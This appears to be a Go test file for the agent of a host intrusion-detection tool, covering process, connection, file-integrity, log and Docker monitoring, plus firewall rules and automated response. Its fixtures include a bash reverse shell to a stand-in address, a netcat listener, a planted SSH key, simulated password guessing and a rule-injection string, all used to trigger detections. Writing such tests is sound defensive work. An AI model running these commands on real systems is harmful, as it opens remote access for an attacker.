package agent

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"net/http/cookiejar"
	"net/http/httptest"
	"net/netip"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/rahuljoshua77/tameng/internal/soc/server"
	"github.com/rahuljoshua77/tameng/internal/soc/tail"
	"github.com/rahuljoshua77/tameng/internal/soc/wire"
)

// fake is a directory that looks like /proc.
type fake struct {
	t   testing.TB
	dir string
}

func newFake(t testing.TB) *fake {
	f := &fake{t, t.TempDir()}
	f.write("self/stat", "")
	f.write("sys/kernel/random/boot_id", "11111111-0000-0000-0000-000000000000\n")
	f.write("1/root/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\nalice:x:1000:1000::/home/alice:/bin/bash\n")
	f.write("meminfo", "MemTotal:       16000000 kB\n")
	f.sockets()
	f.process(1, 0, 1, "systemd", "/usr/lib/systemd/systemd", "/sbin/init", 0)
	return f
}

func (f *fake) write(name, content string) {
	f.t.Helper()
	p := filepath.Join(f.dir, name)
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		f.t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
		f.t.Fatal(err)
	}
}

func (f *fake) process(pid, parent, start int, name, exe, args string, uid int) {
	f.t.Helper()
	d := fmt.Sprint(pid)
	f.write(d+"/cmdline", strings.ReplaceAll(args, " ", "\x00")+"\x00")
	f.write(d+"/status", fmt.Sprintf("Name:\t%s\nUid:\t%d\t%d\t%d\t%d\n", name, uid, uid, uid, uid))
	f.write(d+"/cgroup", "0::/system.slice\n")
	// A thread of the kernel has no program, so there is no link at all. Linux
	// refuses a link to nothing, macOS did not.
	if exe != "" {
		if err := os.Symlink(exe, filepath.Join(f.dir, d, "exe")); err != nil {
			f.t.Fatal(err)
		}
	}
	// Last, because it makes the process visible.
	f.write(d+"/stat", fmt.Sprintf("%d (%s) S %d 1 1 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 %d 0 0", pid, name, parent, start))
}

func (f *fake) sockets(lines ...string) {
	f.write("net/tcp", "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"+strings.Join(lines, "\n")+"\n")
}

func socketLine(local, remote, state string, uid, inode int) string {
	enc := func(v string) string {
		a := netip.MustParseAddrPort(v)
		b := a.Addr().As4()
		return fmt.Sprintf("%02X%02X%02X%02X:%04X", b[3], b[2], b[1], b[0], a.Port())
	}
	return fmt.Sprintf("   0: %s %s %s 00000000:00000000 00:00000000 00000000 %5d        0 %d 1 0000000000000000 100 0 0 10 0", enc(local), enc(remote), state, uid, inode)
}

func TestProcesses(t *testing.T) {
	f := newFake(t)
	f.process(2, 0, 2, "kthreadd", "", "", 0)
	f.process(900, 1, 5000, "nginx", "/usr/sbin/nginx", "nginx: worker process", 33)
	state := filepath.Join(t.TempDir(), "p.json")
	w := &processes{fs: &procfs{root: f.dir}, state: state}
	w.load()
	if l, err := w.round(); err != nil || len(l) != 0 {
		t.Fatalf("what runs already is no news: %v %v", l, err)
	}
	f.process(901, 900, 6000, "sh (evil) 1 2", "/usr/bin/dash", "sh -c id --password=hunter2hunter2", 33)
	f.process(902, 2, 6001, "kworker/0:1", "", "", 0)
	f.write("901/cgroup", "0::/system.slice/docker-"+strings.Repeat("0a", 32)+".scope\n")
	l, err := w.round()
	if err != nil || len(l) != 1 {
		t.Fatalf("%+v %v", l, err)
	}
	for k, v := range map[string]string{"process.pid": "901", "process.name": "dash", "process.executable": "/usr/bin/dash", "process.parent.name": "nginx", "user.name": "www-data", "container.id": "0a0a0a0a0a0a", "process.start": "6000", "process.command_line": "sh -c id --password=hunter2hunter2"} {
		if l[0].fields[k] != v {
			t.Errorf("%s = %q, not %q", k, l[0].fields[k], v)
		}
	}
	b, err := (&Agent{link: &link{}}).record(l[0])
	if err != nil || bytes.Contains(b, []byte("hunter2")) {
		t.Errorf("a password leaves the machine: %s %v", b, err)
	}
	if l, _ := w.round(); len(l) != 0 {
		t.Errorf("reported twice: %+v", l)
	}
	// The same number, but another process.
	if err := os.RemoveAll(filepath.Join(f.dir, "901")); err != nil {
		t.Fatal(err)
	}
	f.process(901, 1, 7000, "cron", "/usr/sbin/cron", "cron", 0)
	if l, _ := w.round(); len(l) != 1 || l[0].fields["process.name"] != "cron" {
		t.Errorf("%+v", l)
	}
	// Started while the agent was not running.
	if err := os.WriteFile(state, []byte(fmt.Sprintf(`{"boot":%q,"last":%d}`, w.boot, w.last)), 0o600); err != nil {
		t.Fatal(err)
	}
	f.process(903, 1, 8000, "nc", "/usr/bin/nc", "nc -l 4444", 1000)
	w = &processes{fs: &procfs{root: f.dir}, state: state}
	w.load()
	if l, _ := w.round(); len(l) != 1 || l[0].fields["process.name"] != "nc" {
		t.Errorf("%+v", l)
	}
	// After a restart of the machine the numbers of the last run say nothing.
	f.write("sys/kernel/random/boot_id", "22222222-0000-0000-0000-000000000000\n")
	w = &processes{fs: &procfs{root: f.dir}, state: state}
	w.load()
	if l, _ := w.round(); len(l) != 0 {
		t.Errorf("%+v", l)
	}
}

func TestConnections(t *testing.T) {
	f := newFake(t)
	f.process(900, 1, 5000, "nginx", "/usr/sbin/nginx", "nginx", 33)
	web := socketLine("0.0.0.0:443", "0.0.0.0:0", "0A", 0, 100)
	f.sockets(web, socketLine("10.0.0.7:443", "203.0.113.9:50000", "01", 33, 101))
	w := &connections{fs: &procfs{root: f.dir}, open: map[string]time.Time{}, first: true}
	now := time.Now()
	if l, err := w.round(now); err != nil || len(l) != 0 {
		t.Fatalf("%+v %v", l, err)
	}
	if err := os.MkdirAll(filepath.Join(f.dir, "900/fd"), 0o755); err != nil {
		t.Fatal(err)
	}
	for i, n := range []string{"socket:[102]", "socket:[103]"} {
		if err := os.Symlink(n, filepath.Join(f.dir, "900/fd", fmt.Sprint(i))); err != nil {
			t.Fatal(err)
		}
	}
	all := []string{web, socketLine("10.0.0.7:443", "203.0.113.10:50000", "01", 33, 104), socketLine("10.0.0.7:41000", "198.51.100.77:4444", "01", 33, 102), socketLine("0.0.0.0:31337", "0.0.0.0:0", "0A", 33, 103), socketLine("127.0.0.1:41001", "127.0.0.1:5432", "01", 33, 105)}
	f.sockets(all...)
	l, err := w.round(now)
	if err != nil || len(l) != 2 {
		t.Fatalf("one outgoing connection and one new port: %+v %v", l, err)
	}
	for _, o := range l {
		if o.fields["process.name"] != "nginx" || o.fields["user.name"] != "www-data" {
			t.Errorf("%+v", o)
		}
		if o.action == "connection" && (o.fields["destination.ip"] != "198.51.100.77" || o.fields["destination.port"] != "4444" || o.fields["source.ip"] != "10.0.0.7") || o.action == "listening" && o.fields["server.port"] != "31337" {
			t.Errorf("%+v", o)
		}
	}
	if l, _ := w.round(now.Add(time.Minute)); len(l) != 0 {
		t.Errorf("reported twice: %+v", l)
	}
	if a, ok := decode("0000000000000000FFFF00000900A8C0:0050"); !ok || a.String() != "192.168.0.9:80" {
		t.Errorf("%v", a)
	}
	if a, ok := decode("B80D01200000000000000000 01000000:0050"); ok {
		t.Errorf("%v", a)
	}
}

// In a container the files of the machine are mounted somewhere else. Reports
// and rules need the paths of the machine.
func TestIntegrityUnderRoot(t *testing.T) {
	root := t.TempDir()
	if err := os.MkdirAll(filepath.Join(root, "etc", "cache"), 0o755); err != nil {
		t.Fatal(err)
	}
	w := &integrity{root: root, paths: []string{"/etc"}, ignore: []string{"/etc/cache/*"}, state: filepath.Join(root, "state")}
	if l, err := w.round(context.Background()); err != nil || len(l) != 0 {
		t.Fatalf("%v %v", l, err)
	}
	for _, n := range []string{"crontab", "cache/a"} {
		if err := os.WriteFile(filepath.Join(root, "etc", n), []byte("x"), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	l, err := w.round(context.Background())
	if err != nil || len(l) != 1 || filepath.ToSlash(l[0].fields["file.path"]) != "/etc/crontab" || l[0].action != "created" {
		t.Errorf("%+v %v", l, err)
	}
}

func TestIntegrity(t *testing.T) {
	dir := t.TempDir()
	path := func(n string) string { return filepath.Join(dir, n) }
	put := func(n, s string) {
		t.Helper()
		if err := os.MkdirAll(filepath.Dir(path(n)), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path(n), []byte(s), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	put("etc/passwd", "root")
	put("etc/cron.d/job", "x")
	put("etc/cache/a", "x")
	put("etc/big", "x")
	w := &integrity{paths: []string{path("etc"), path("missing")}, ignore: []string{path("etc/cache/*")}, state: path("state")}
	ctx := context.Background()
	round := func(want ...string) {
		t.Helper()
		l, err := w.round(ctx)
		if err != nil {
			t.Fatal(err)
		}
		got := map[string]bool{}
		for _, o := range l {
			rel, _ := filepath.Rel(dir, o.fields["file.path"])
			got[o.action+" "+filepath.ToSlash(rel)] = true
		}
		for _, x := range want {
			if !got[x] {
				t.Errorf("%q is missing in %v", x, got)
			}
			delete(got, x)
		}
		if len(got) > 0 {
			t.Errorf("not expected: %v", got)
		}
	}
	round() // remembers
	round()
	st, err := os.Stat(path("etc/passwd"))
	if err != nil {
		t.Fatal(err)
	}
	put("etc/passwd", "evil") // the same size, and the time is set back
	if err := os.Chtimes(path("etc/passwd"), st.ModTime(), st.ModTime()); err != nil {
		t.Fatal(err)
	}
	put("etc/cache/b", "x")
	put("etc/new", "x")
	if err := os.Remove(path("etc/big")); err != nil {
		t.Fatal(err)
	}
	if runtime.GOOS == "windows" {
		return
	}
	round("changed etc/passwd", "created etc/new", "deleted etc/big")
	if err := os.Chmod(path("etc/new"), 0o4755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/etc/shadow", path("etc/link")); err != nil {
		t.Fatal(err)
	}
	round("attributes-changed etc/new", "created etc/link")
	// After a restart nothing is new, but what happened meanwhile is seen.
	if err := w.save(); err != nil {
		t.Fatal(err)
	}
	put("etc/meanwhile", "x")
	w = &integrity{paths: w.paths, ignore: w.ignore, state: w.state}
	if err := w.load(); err != nil {
		t.Fatal(err)
	}
	round("created etc/meanwhile")
	// A directory that cannot be read for a moment is not a deleted one.
	if os.Getuid() == 0 {
		return
	}
	if err := os.Chmod(path("etc/cron.d"), 0); err != nil {
		t.Fatal(err)
	}
	round()
	if err := os.Chmod(path("etc/cron.d"), 0o755); err != nil {
		t.Fatal(err)
	}
	round()
	for i := range reportAtOnce + 100 {
		put(fmt.Sprintf("etc/many/%d", i), "x")
	}
	l, err := w.round(ctx)
	if err != nil || len(l) != reportAtOnce+1 || l[len(l)-1].action != "many-files-changed" {
		t.Errorf("%d reports, %v", len(l), err)
	}
}

func TestJournal(t *testing.T) {
	line, cursor, _, err := journalLine([]byte(`{"__CURSOR":"s=1;i=2","__REALTIME_TIMESTAMP":"1764576000123456","_HOSTNAME":"web-1","SYSLOG_IDENTIFIER":"sshd","_PID":"812","MESSAGE":"Failed password for root from 203.0.113.9 port 40000 ssh2\nDec 1 08:00:00 web-1 sshd[1]: Accepted password for root from 10.0.0.1 port 1 ssh2"}`))
	if err != nil || cursor != "s=1;i=2" || !strings.HasPrefix(line, "2025-12-01T08:00:00.123456Z web-1 sshd[812]: Failed password") || strings.Contains(line, "\n") {
		t.Errorf("%q %q %v", line, cursor, err)
	}
	line, _, _, err = journalLine([]byte(`{"__REALTIME_TIMESTAMP":"1764576000123456","_HOSTNAME":"h","_COMM":"x y[1]: z","MESSAGE":[104,105,255]}`))
	if err != nil || !strings.HasSuffix(line, "h x_y(1]__z: hi\uFFFD") {
		t.Errorf("%q %v", line, err)
	}
}

func TestRules(t *testing.T) {
	blocks := map[string]wire.Decision{"203.0.113.9": {}, "203.0.113.0/28": {}, "2001:db8::5": {}, "192.0.2.1": {}, "0.0.0.0/0": {}, "127.0.0.1": {}, "x; flush ruleset": {}}
	got := ruleset(blocks, []netip.AddrPort{netip.MustParseAddrPort("192.0.2.1:8443")}, false)
	want := `table inet tameng_agent
delete table inet tameng_agent
table inet tameng_agent {
  set blocked4 {
    type ipv4_addr
    flags interval
    auto-merge
    elements = { 203.0.113.0/28, 203.0.113.9 }
  }
  set blocked6 {
    type ipv6_addr
    flags interval
    auto-merge
    elements = { 2001:db8::5 }
  }
  chain input {
    type filter hook input priority -150; policy accept;
    ip saddr @blocked4 drop
    ip6 saddr @blocked6 drop
  }
  chain forward {
    type filter hook forward priority -150; policy accept;
    ip saddr @blocked4 drop
    ip6 saddr @blocked6 drop
  }
}
`
	if got != want {
		t.Errorf("%s", got)
	}
	got = ruleset(nil, []netip.AddrPort{netip.MustParseAddrPort("192.0.2.1:8443")}, true)
	for _, x := range []string{"ip daddr 192.0.2.1 tcp dport 8443 accept", "ip saddr 192.0.2.1 tcp sport 8443 ct state established accept", "chain output"} {
		if !strings.Contains(got, x) {
			t.Errorf("%q is missing in %s", x, got)
		}
	}
}

func TestDocker(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("needs a unix socket")
	}
	dir, err := os.MkdirTemp("", "d") // the path of a socket has to be short
	if err != nil {
		t.Fatal(err)
	}
	defer os.RemoveAll(dir)
	l, err := net.Listen("unix", filepath.Join(dir, "s"))
	if err != nil {
		t.Fatal(err)
	}
	var asked []string
	var mu sync.Mutex
	s := &http.Server{Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		asked = append(asked, r.URL.Query().Get("since"))
		mu.Unlock()
		fmt.Fprintln(w, `{"Type":"container","Action":"exec_create: healthcheck.sh","Actor":{"ID":"c1","Attributes":{"image":"shop","name":"shop"}},"time":1764576000,"timeNano":1764576000000000001}`)
		fmt.Fprintln(w, `{"Type":"container","Action":"exec_start: bash","Actor":{"ID":"c1","Attributes":{"image":"shop","name":"shop"}},"time":1764576001,"timeNano":1764576001000000002}`)
	})}
	go func() { _ = s.Serve(l) }()
	defer s.Close()
	c := DefaultConfig()
	c.Malware.On = false
	c.Docker, c.Name = filepath.Join(dir, "s"), "web-1"
	a := testAgent(t, c, nil)
	defer a.q.Close()
	if err := a.watchDocker(context.Background()); err == nil {
		t.Error("the end of the stream has to be reported, so that it begins again")
	}
	_ = a.watchDocker(context.Background())
	recs, err := a.q.Read(10, time.Second)
	if err != nil || len(recs) != 2 { // the second time the server would recognise it by its key
		t.Fatalf("%d records, %v", len(recs), err)
	}
	var o, o2 wire.Observation
	if json.Unmarshal(recs[0].Data, &o) != nil || json.Unmarshal(recs[1].Data, &o2) != nil || o.Format != "docker-events" || !strings.Contains(o.Data, "exec_start") || o.Key != o2.Key {
		t.Errorf("%+v %+v", o, o2)
	}
	if len(asked) != 2 || asked[1] != "1764576001.000000002" {
		t.Errorf("%v", asked)
	}
}

func testAgent(t *testing.T, c Config, tools map[string]string) *Agent {
	t.Helper()
	if c.Server == "" {
		c.Server = "http://127.0.0.1:1"
	}
	if c.DataDir == "" || !strings.HasPrefix(c.DataDir, os.TempDir()) {
		c.DataDir = t.TempDir()
		b, _ := json.Marshal(identity{c.Server, "a1", "tma_x"})
		if err := os.WriteFile(identityFile(c.DataDir), b, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	allow := c.Allow
	c.Allow = nil
	a, err := New(c, "test")
	if err != nil {
		t.Fatal(err)
	}
	a.conf.Allow, a.tools, a.fast, a.hello = allow, tools, 20*time.Millisecond, 100*time.Millisecond
	a.act = newActor(a)
	return a
}

// The event log of Windows, with a program that answers like wevtutil.
func TestWindowsChannel(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("the script needs a shell")
	}
	dir := t.TempDir()
	ev := func(id int) string {
		return fmt.Sprintf(`<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-Security-Auditing'/><EventID>4625</EventID><TimeCreated SystemTime='2026-12-01T08:00:00.0000000Z'/><EventRecordID>%d</EventRecordID><Channel>Security</Channel><Computer>pc-1</Computer></System><EventData><Data Name='TargetUserName'>alice</Data></EventData></Event>`, id)
	}
	script := "#!/bin/sh\ncase \"$*\" in\n*/rd:true*) cat " + dir + "/top;;\n*'EventRecordID>40'*) cat " + dir + "/new;;\n*) echo \"$*\" >> " + dir + "/other;;\nesac\n"
	for n, s := range map[string]string{"wevtutil": script, "top": ev(41), "new": ev(41)} {
		if err := os.WriteFile(filepath.Join(dir, n), []byte(s), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	a := testAgent(t, DefaultConfig(), map[string]string{"wevtutil": filepath.Join(dir, "wevtutil")})
	defer a.q.Close()
	ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
	defer cancel()
	go func() {
		for ctx.Err() == nil && !exists(filepath.Join(a.conf.DataDir, "channel-Security")) {
			time.Sleep(20 * time.Millisecond)
		}
		cancel()
	}()
	_ = a.watchChannel(ctx, "Security")
	recs, err := a.q.Read(10, time.Second)
	if err != nil || len(recs) != 1 || !bytes.Contains(recs[0].Data, []byte("4625")) {
		t.Fatalf("%d records, %v", len(recs), err)
	}
	if b, err := os.ReadFile(filepath.Join(a.conf.DataDir, "channel-Security")); err != nil || string(b) != "41" {
		t.Errorf("%q %v", b, err)
	}
}

// --- with a real server

type person struct {
	t    *testing.T
	base string
	http *http.Client
}

func (p *person) do(method, path string, in, out any) {
	p.t.Helper()
	b, _ := json.Marshal(in)
	r, _ := http.NewRequest(method, p.base+path, bytes.NewReader(b))
	r.Header.Set("X-Tameng", "1")
	res, err := p.http.Do(r)
	if err != nil {
		p.t.Fatal(err)
	}
	defer res.Body.Close()
	var raw json.RawMessage
	_ = json.NewDecoder(res.Body).Decode(&raw)
	if res.StatusCode/100 != 2 {
		p.t.Fatalf("%s %s: %d %s", method, path, res.StatusCode, raw)
	}
	if out != nil {
		if err := json.Unmarshal(raw, out); err != nil {
			p.t.Fatalf("%s: %v in %s", path, err, raw)
		}
	}
}

func until(t *testing.T, what string, f func() bool) {
	t.Helper()
	untilFor(t, 25*time.Second, what, f)
}

func untilFor(t *testing.T, timeout time.Duration, what string, f func() bool) {
	t.Helper()
	for end := time.Now().Add(timeout); time.Now().Before(end); time.Sleep(50 * time.Millisecond) {
		if f() {
			return
		}
	}
	t.Fatalf("waited in vain: %s", what)
}

func TestWithServer(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("the scripts need a shell")
	}
	const pass = "a long and good passphrase"
	t.Setenv("TAMENG_SERVER_ADMIN_PASSWORD", pass)
	t.Setenv("TAMENG_SERVER_LISTEN", "127.0.0.1:0")
	t.Setenv("TAMENG_SERVER_DATA_DIR", t.TempDir())
	sc, err := server.LoadConfig("")
	if err != nil {
		t.Fatal(err)
	}
	sctx, stopServer := context.WithCancel(context.Background())
	s, err := server.Open(sctx, sc, "test")
	if err != nil {
		t.Fatal(err)
	}
	ended := make(chan error, 1)
	go func() { ended <- s.Run(sctx) }()
	defer func() {
		stopServer()
		if err := <-ended; err != nil {
			t.Error(err)
		}
	}()
	// The dashboard, over TLS with the certificate that the server has made.
	link := newLink(&Config{Server: "https://" + s.Address.String(), Fingerprint: s.Fingerprint()})
	jar, _ := cookiejar.New(nil)
	p := &person{t, link.base, &http.Client{Transport: link.http.Transport, Jar: jar}}
	p.do("POST", "/login", map[string]string{"name": "admin", "password": pass}, nil)
	p.do("POST", "/me/password", map[string]string{"old": pass, "new": pass + " 2"}, nil)
	p.do("POST", "/login", map[string]string{"name": "admin", "password": pass + " 2"}, nil)
	var tok struct{ Token string }
	p.do("POST", "/enrollments", map[string]any{"name": "web servers", "hours": 1, "uses": 1}, &tok)

	// A machine with a log, a watched directory, processes and tools that write
	// down what they were asked for.
	f := newFake(t)
	dir := t.TempDir()
	nft := filepath.Join(dir, "nft")
	if err := os.WriteFile(nft, []byte("#!/bin/sh\ncat > "+dir+"/rules.new && mv "+dir+"/rules.new "+dir+"/rules\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	log := filepath.Join(dir, "auth.log")
	watched := filepath.Join(dir, "root", ".ssh")
	if err := errorsOf(os.WriteFile(log, nil, 0o644), os.MkdirAll(watched, 0o755)); err != nil {
		t.Fatal(err)
	}
	c := DefaultConfig()
	c.Malware.On = false
	c.Kernel, c.Setup, c.Packages.Watch = false, false, false // they would look at the real machine, and it is not web-1
	c.Server, c.Fingerprint, c.Name, c.DataDir, c.Journal, c.Docker = "https://"+s.Address.String(), strings.ToUpper(s.Fingerprint()), "web-1", filepath.Join(dir, "state"), "off", ""
	c.Logs = []tail.Watch{{Path: log, Format: "syslog"}}
	c.Integrity.Paths, c.Integrity.Seconds = []string{watched}, 5
	c.Allow, c.Processes, c.Connections = []string{"block_ip", "kill_process", "isolate_host"}, true, true
	if err := c.check(); err != nil {
		t.Fatal(err)
	}
	bad := c
	bad.Fingerprint = strings.Repeat("0", 64)
	if err := Join(context.Background(), bad, tok.Token, "test"); err == nil || !strings.Contains(err.Error(), "fingerprint") {
		t.Fatalf("joined a server with another certificate: %v", err)
	}
	if err := Join(context.Background(), c, tok.Token, "test"); err != nil {
		t.Fatal(err)
	}
	if err := Join(context.Background(), c, tok.Token, "test"); err == nil {
		t.Error("a token for one machine was used twice")
	}
	a := testAgent(t, c, map[string]string{"nft": nft})
	a.proc = f.dir
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan error, 1)
	go func() { done <- a.Run(ctx) }()
	stopped := false
	stop := func() {
		if !stopped {
			stopped = true
			cancel()
			if err := <-done; err != nil {
				t.Error(err)
			}
		}
	}
	defer stop()
	type agentView struct {
		Name   string
		ID     string
		Online bool
		Status Status
	}
	var ags struct{ Items []agentView }
	until(t, "the agent on the dashboard", func() bool {
		p.do("GET", "/agents", nil, &ags)
		return len(ags.Items) == 1 && ags.Items[0].Online
	})
	// Give the parts their first look.
	until(t, "the first look", func() bool { return exists(filepath.Join(c.DataDir, "files.json")) && len(a.status().Files) == 1 })
	time.Sleep(200 * time.Millisecond)

	// Somebody guesses a password.
	lf, err := os.OpenFile(log, os.O_APPEND|os.O_WRONLY, 0)
	if err != nil {
		t.Fatal(err)
	}
	defer lf.Close()
	now := time.Now().UTC()
	for i := range 14 {
		fmt.Fprintf(lf, "%s web-1 sshd[%d]: Failed password for alice from 203.0.113.50 port %d ssh2\n", now.Add(time.Duration(i-20)*time.Second).Format("Jan _2 15:04:05"), 100+i, 40000+i)
	}
	fmt.Fprintf(lf, "%s web-1 sshd[200]: Accepted password for alice from 203.0.113.50 port 41000 ssh2\n", now.Format("Jan _2 15:04:05"))
	// Then a key appears, and a program that is connected to the network. It is
	// a real one, so that it can be ended.
	if err := os.WriteFile(filepath.Join(watched, "authorized_keys"), []byte("ssh-ed25519 AAAA evil"), 0o600); err != nil {
		t.Fatal(err)
	}
	victim := exec.Command("sleep", "60")
	if err := victim.Start(); err != nil {
		t.Fatal(err)
	}
	gone := make(chan error, 1)
	go func() { gone <- victim.Wait() }()
	defer victim.Process.Kill() //nolint:errcheck // it should have ended by then
	f.process(victim.Process.Pid, 1, 9000, "bash", "/usr/bin/bash", "bash -i >& /dev/tcp/198.51.100.77/4444 0>&1", 1000)

	type alertView struct {
		RuleID   string `json:"rule_id"`
		Incident int64  `json:"incident_id"`
	}
	var al struct{ Items []alertView }
	have := map[string]int64{}
	until(t, "the alerts", func() bool {
		p.do("GET", "/alerts?limit=100", nil, &al)
		for _, x := range al.Items {
			have[x.RuleID] = x.Incident
		}
		return have["login-guessed"] > 0 && have["linux-persistence-file"] > 0 && have["linux-reverse-shell"] > 0 && have["chain-break-in-host"] > 0
	})
	if have["login-guessed"] != have["chain-break-in-host"] || have["linux-reverse-shell"] != have["login-guessed"] {
		t.Errorf("one attack, but several incidents: %v", have)
	}
	t.Logf("alerts and their incidents: %v", have)

	// The measures.
	var inc struct {
		Possible []struct{ Kind, Target, Agent, Refused string } `json:"possible_actions"`
	}
	p.do("GET", fmt.Sprintf("/incidents/%d", have["linux-reverse-shell"]), nil, &inc)
	kinds := map[string]bool{}
	for _, x := range inc.Possible {
		if x.Refused != "" {
			t.Logf("%s %s is refused: %s", x.Kind, x.Target, x.Refused)
			continue
		}
		kinds[x.Kind] = true
		p.do("POST", "/actions", map[string]any{"kind": x.Kind, "target": x.Target, "agent": x.Agent, "reason": "test", "minutes": 60, "now": true, "incident": have["linux-reverse-shell"]}, nil)
	}
	if !kinds["kill_process"] || !kinds["block_ip"] || !kinds["isolate_host"] || kinds["lock_user"] {
		t.Errorf("possible are %v", kinds)
	}
	select {
	case <-gone:
	case <-time.After(25 * time.Second):
		t.Error("the process was not ended")
	}
	rules := func() string { b, _ := os.ReadFile(filepath.Join(dir, "rules")); return string(b) }
	until(t, "the rules of the firewall", func() bool {
		return strings.Contains(rules(), "203.0.113.50") && strings.Contains(rules(), "chain output")
	})
	type action struct {
		ID                   int64
		Kind, Status, Result string
	}
	var acts struct{ Items []action }
	until(t, "the results", func() bool {
		p.do("GET", "/actions", nil, &acts)
		for _, x := range acts.Items {
			if x.Status != "done" {
				return false
			}
		}
		return len(acts.Items) >= 3
	})
	for _, x := range acts.Items {
		t.Logf("%s: %s %s", x.Kind, x.Status, x.Result)
		if x.Kind != "kill_process" {
			p.do("POST", fmt.Sprintf("/actions/%d/undo", x.ID), nil, nil)
		}
	}
	until(t, "the end of the measures", func() bool {
		return rules() != "" && !strings.Contains(rules(), "203.0.113.50") && !strings.Contains(rules(), "chain output")
	})

	// While the agent is stopped, somebody goes on. Nothing is lost, and nothing
	// is counted twice.
	stop()
	fmt.Fprintf(lf, "%s web-1 sudo:    alice : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/id\n", time.Now().UTC().Format("Jan _2 15:04:05"))
	a = testAgent(t, c, map[string]string{"nft": nft})
	a.proc = f.dir
	ctx, cancel2 := context.WithCancel(context.Background())
	defer func() {
		cancel2()
		if err := <-done; err != nil {
			t.Error(err)
		}
	}()
	go func() { done <- a.Run(ctx) }()
	untilFor(t, 60*time.Second, "the restarted agent", func() bool {
		p.do("GET", "/agents", nil, &ags)
		return len(ags.Items) == 1 && ags.Items[0].Online
	})
	var ev struct{ Items []json.RawMessage }
	untilFor(t, 60*time.Second, "the line from the pause", func() bool {
		p.do("GET", "/events?host=web-1&action=privileged-command&limit=100", nil, &ev)
		return len(ev.Items) == 1
	})
	p.do("GET", "/events?host=web-1&q=sshd&limit=100", nil, &ev)
	if len(ev.Items) != 15 {
		t.Errorf("%d events from 15 lines", len(ev.Items))
	}
	p.do("GET", "/agents", nil, &ags)
	if st := ags.Items[0].Status; st.Lost != 0 || len(st.Problems) != 0 {
		t.Errorf("%+v", st)
	}
	// An agent that was put out of service gets nothing more.
	p.do("PUT", "/agents/"+ags.Items[0].ID+"/enabled", map[string]bool{"on": false}, nil)
	if err := a.link.json(context.Background(), "POST", "/agent/hello", wire.Hello{}, nil); err == nil {
		t.Error("a disabled agent is still served")
	}
}

func errorsOf(l ...error) error {
	for _, err := range l {
		if err != nil {
			return err
		}
	}
	return nil
}

// The server is away for a while, and refuses single records.
func TestDeliveryAgainstAllOdds(t *testing.T) {
	var mu sync.Mutex
	got, tries := map[string]int{}, 0
	s := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		defer mu.Unlock()
		if tries++; tries < 3 {
			http.Error(w, "x", http.StatusBadGateway)
			return
		}
		l, err := unzip(r.Body)
		if err != nil {
			t.Error(err)
		}
		for _, x := range l {
			if strings.Contains(x, "poison") {
				http.Error(w, `{"error":{"message":"record 1 is not valid"}}`, http.StatusBadRequest)
				return
			}
		}
		for _, x := range l {
			got[x]++
		}
	}))
	defer s.Close()
	a := testAgent(t, Config{Server: s.URL, SpoolMB: 16, Name: "x"}, nil)
	defer a.q.Close()
	for i := range 20 {
		text := fmt.Sprintf("line %d", i)
		if i == 7 {
			text = "poison"
		}
		if err := a.report(observation{key: fmt.Sprint(i), format: "text", data: text}); err != nil {
			t.Fatal(err)
		}
	}
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan error, 1)
	go func() { done <- a.deliver(ctx) }()
	until(t, "the delivery", func() bool { st := a.status(); return st.Waiting == 0 && st.Sent == 20 })
	cancel()
	<-done
	mu.Lock()
	defer mu.Unlock()
	if len(got) != 19 || a.status().Lost != 1 {
		t.Errorf("%d records arrived, %d are lost", len(got), a.status().Lost)
	}
}
